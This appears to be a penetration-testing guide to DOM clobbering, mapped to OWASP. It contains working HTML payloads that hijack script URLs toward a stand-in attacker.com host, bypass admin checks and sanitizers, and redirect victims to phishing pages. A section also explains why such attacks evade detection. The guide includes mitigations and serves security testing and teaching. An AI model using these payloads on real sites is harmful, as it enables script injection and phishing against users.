# DOM Clobbering

> **OWASP Mapping:** WSTG-CLNT-01 — Testing for DOM-Based Cross-Site Scripting
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-79
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

DOM clobbering exploits the browser's legacy behavior of making HTML elements with `id` or `name` attributes accessible as properties of the `document` object and the `window` object. By injecting carefully crafted HTML elements, an attacker can overwrite global JavaScript variables, object properties, and DOM API references that the application's code relies on. This can lead to XSS, logic bypasses, or denial of service — even when traditional XSS vectors (script tags, event handlers) are blocked by HTML sanitizers.

DOM clobbering is particularly valuable in contexts where HTML injection is possible but JavaScript execution is restricted — for example, when DOMPurify or similar sanitizers strip all event handlers and script elements but allow benign HTML elements like `<a>`, `<img>`, `<form>`, and `<input>`. These seemingly harmless elements can clobber global variables that influence application behavior.

## Technical Deep-Dive

### Named Element Access Fundamentals

Browsers implement "named access on the Window object" — elements with `id` attributes become global properties:

```html
<div id="config">test</div>
<script>
  console.log(window.config);        // <div id="config">test</div>
  console.log(typeof window.config); // "object" (HTMLDivElement)
</script>
```

Similarly, elements with `name` attributes on certain elements:

```html
<img name="data" src="x">
<embed name="settings">
<form name="options"></form>

<script>
  console.log(window.data);     // <img name="data" src="x">
  console.log(document.options); // <form name="options">
</script>
```

Key behaviors:

- `id` attributes create properties on both `window` and `document`
- `name` attributes create properties on `document` (and `window` for certain elements)
- If a JavaScript variable is not explicitly declared, accessing it falls through to the window property
- HTML collections are returned when multiple elements share the same `id` or `name`

### Overwriting Global Variables

#### Basic Variable Clobbering

If application code does:

```javascript
if (typeof config === 'undefined') {
  config = {apiUrl: '/api', debug: false};
}
// Later:
fetch(config.apiUrl + '/user/profile');
```

An attacker injects:

```html
<a id="config" href="https://attacker.com/fake-api">
```

Now `window.config` is the `<a>` element. `config.apiUrl` returns `undefined`, but `config.href` returns `https://attacker.com/fake-api`. If the code accesses properties that exist on DOM elements, the attacker controls the value.

#### Accessing String Values via href/src

DOM elements coerced to strings produce their `href`, `src`, or `toString()` value:

```html
<a id="url" href="https://attacker.com/malicious.js"></a>
<script>
  // If code does: var scriptUrl = url || defaultUrl;
  // String(window.url) === "https://attacker.com/malicious.js"
</script>
```

This works because `HTMLAnchorElement.toString()` returns the `href` value.

#### Nested Property Clobbering

To clobber nested properties like `config.apiUrl`, use a form with a named input:

```html
<form id="config">
  <input name="apiUrl" value="https://attacker.com">
</form>

<script>
  console.log(config.apiUrl);       // <input name="apiUrl" value="...">
  console.log(config.apiUrl.value); // "https://attacker.com"
</script>
```

For deeper nesting, chain anchor elements:

```html
<a id="config" name="config" href="https://x">
<a id="config" name="apiUrl" href="https://attacker.com/api">

<script>
  // window.config is now an HTMLCollection [a#config, a#config]
  // This does NOT directly give config.apiUrl — HTMLCollection indexed by name
</script>
```

A more reliable deep clobbering technique uses `form` + `input`:

```html
<form id="obj"><input name="prop" value="clobbered"></form>
<!-- obj.prop is the input element, obj.prop.value is "clobbered" -->
```

#### Three-Level Deep Clobbering with iframe

For three levels deep (`a.b.c`), use an iframe with `srcdoc`:

```html
<iframe name="a" srcdoc="<a id='b' href='controlled-value'></a>"></iframe>

<script>
  // After iframe loads:
  // window.a.b.toString() === "controlled-value"
  // Achieves: a.b (as string) clobbering
</script>
```

### Clobbering Form Attributes

Forms have named access to their elements:

```html
<form id="loginForm">
  <input name="action" value="https://attacker.com/steal">
  <input name="method" value="POST">
</form>

<script>
  // loginForm.action is now the <input> element, NOT the form action URL
  // loginForm.method is now the <input> element, NOT "POST"/"GET"
  // This breaks form.action and form.method references
</script>
```

This can disrupt JavaScript that reads form properties:

```javascript
// Application code
var form = document.getElementById('loginForm');
var url = form.action; // Now returns <input> element instead of URL
fetch(url, {method: form.method, body: new FormData(form)});
// This fetch will fail or behave unexpectedly
```

### Clobbering document Properties

Certain `document` properties can be overwritten:

```html
<!-- Clobber document.cookie -->
<form name="cookie"><input name="value" value="fake"></form>
<!-- document.cookie is now the <form> element -->

<!-- Clobber document.body -->
<img name="body" src="x">
<!-- document.body could be affected in some contexts -->

<!-- Clobber document.getElementById -->
<form id="getElementById"></form>
<!-- document.getElementById is now the <form> element -->
<!-- All subsequent getElementById calls will fail -->
```

Clobbering `document.getElementById` is a denial-of-service vector — it breaks any JavaScript that relies on this API.

### Chaining DOM Clobbering with Other Vulnerabilities

#### DOM Clobbering to XSS

Pattern: Application checks if a library is loaded by testing a global variable:

```javascript
if (typeof jQuery === 'undefined') {
  var script = document.createElement('script');
  script.src = config.cdnUrl + '/jquery.min.js';
  document.head.appendChild(script);
}
```

Clobber `config` to control the script source:

```html
<a id="config" href="https://attacker.com"></a>
```

If the code does `config.cdnUrl.toString()` or string concatenation with `config`, the attacker controls the loaded script URL.

#### DOM Clobbering to Logic Bypass

```javascript
// Application code: check if user is admin
if (window.isAdmin) {
  showAdminPanel();
}
```

Inject:

```html
<img id="isAdmin" src="x">
```

Now `window.isAdmin` is truthy (an HTMLElement), and the admin panel is shown.

#### DOM Clobbering + Prototype Pollution

Clobbering can interfere with sanitization libraries that check for specific properties, potentially enabling prototype pollution gadgets to work.

### Framework-Specific Clobbering Vectors

#### DOMPurify Considerations

DOMPurify allows elements with `id` and `name` attributes by default. While DOMPurify itself has protections against clobbering its own internals, application code relying on global variables remains vulnerable.

DOMPurify-specific protections:

- Removes `id` and `name` attributes that would clobber DOMPurify's own properties
- Does NOT protect application-specific global variables

```javascript
// Safe from DOMPurify internal clobbering:
var clean = DOMPurify.sanitize(userInput);
// But application globals can still be clobbered:
document.getElementById('output').innerHTML = clean;
// If clean contains <a id="someGlobal">, the global is clobbered
```

#### Angular

Angular's template compilation can interact with clobbered DOM:

```html
<!-- If injected into Angular template context -->
<form id="$scope"><input name="trustAsHtml" value="true"></form>
```

#### React

React's virtual DOM generally protects against clobbering since it manages its own element references. However, refs and `dangerouslySetInnerHTML` can introduce clobbering vectors.

### Practical Exploitation Scenarios

#### Scenario 1: Script URL Hijacking

Target code:

```javascript
var analyticsUrl = window.analyticsConfig || 'https://analytics.target.com';
var s = document.createElement('script');
s.src = analyticsUrl + '/tracker.js';
document.body.appendChild(s);
```

Exploit (via stored HTML injection like a forum post):

```html
<a id="analyticsConfig" href="https://attacker.com"></a>
```

Result: The application loads `https://attacker.com/tracker.js` — arbitrary JavaScript execution.

#### Scenario 2: Sanitizer Bypass via Clobbered Check

Target code:

```javascript
if (window.sanitizer) {
  output = sanitizer.sanitize(userInput);
} else {
  output = userInput; // Fallback — no sanitization
}
document.getElementById('display').innerHTML = output;
```

Exploit:

```html
<img id="sanitizer" src="x">
```

Now `window.sanitizer` is an HTMLElement (truthy), but `sanitizer.sanitize` is `undefined`. This causes a runtime error before reaching `innerHTML`, or if the code has a try/catch, it falls through to the unsanitized path.

#### Scenario 3: URL Redirection

Target code:

```javascript
var returnUrl = window.returnTo || '/dashboard';
location.href = returnUrl;
```

Exploit:

```html
<a id="returnTo" href="https://attacker.com/phishing"></a>
```

### Detection and Discovery

#### Manual Discovery

Search application JavaScript for patterns vulnerable to clobbering:

```javascript
// Patterns to look for:
window.someVar          // Possibly clobberable
typeof someVar          // Will be "object" instead of "undefined" if clobbered
someVar || defaultValue // Clobbered element is truthy
document.someProperty   // Possibly clobberable
```

In browser DevTools:

```javascript
// Check if a variable is a DOM element (indicates clobbering)
console.log(window.config instanceof HTMLElement); // true if clobbered
```

#### Automated Discovery

Search JavaScript source files for:

- Global variable access without `var`/`let`/`const` declaration
- `window.propertyName` access for configuration
- `typeof variable === 'undefined'` checks (fallback patterns)
- String concatenation with global variables (URL construction)

## Detection & Mitigation Awareness

Mitigations:

- **Freeze critical objects**: `Object.freeze(window.config)` prevents clobbering of explicitly declared variables
- **Use `let`/`const`**: Block-scoped declarations cannot be clobbered by DOM elements
- **Namespace configuration**: Store config in a non-clobberable location (e.g., closure, module)
- **DOMPurify SANITIZE_NAMED_PROPS**: Removes `id` and `name` attributes from sanitized output
- **Content Security Policy**: Strict CSP prevents loaded scripts even if URLs are clobbered

Why detection risk is low:

- No server-side indicators
- Payloads are benign HTML elements (no script tags, no event handlers)
- Traditional XSS detection tools do not flag DOM clobbering
- Requires understanding of application JavaScript to exploit

## Cross-References

- [DOM XSS](xss-dom.md) — DOM clobbering as a source for DOM XSS chains
- [Stored XSS](xss-stored.md) — HTML injection context enabling DOM clobbering
- [CSP Bypass](csp-bypass.md) — CSP considerations for clobbering-based script loading

## References

- PortSwigger Web Security Academy: DOM Clobbering
- "DOM Clobbering Strikes Back" — SoK paper on DOM clobbering
- HTML Living Standard: Named access on the Window object
- CWE-79: Improper Neutralization of Input During Web Page Generation
- DOMPurify documentation: SANITIZE_NAMED_PROPS option
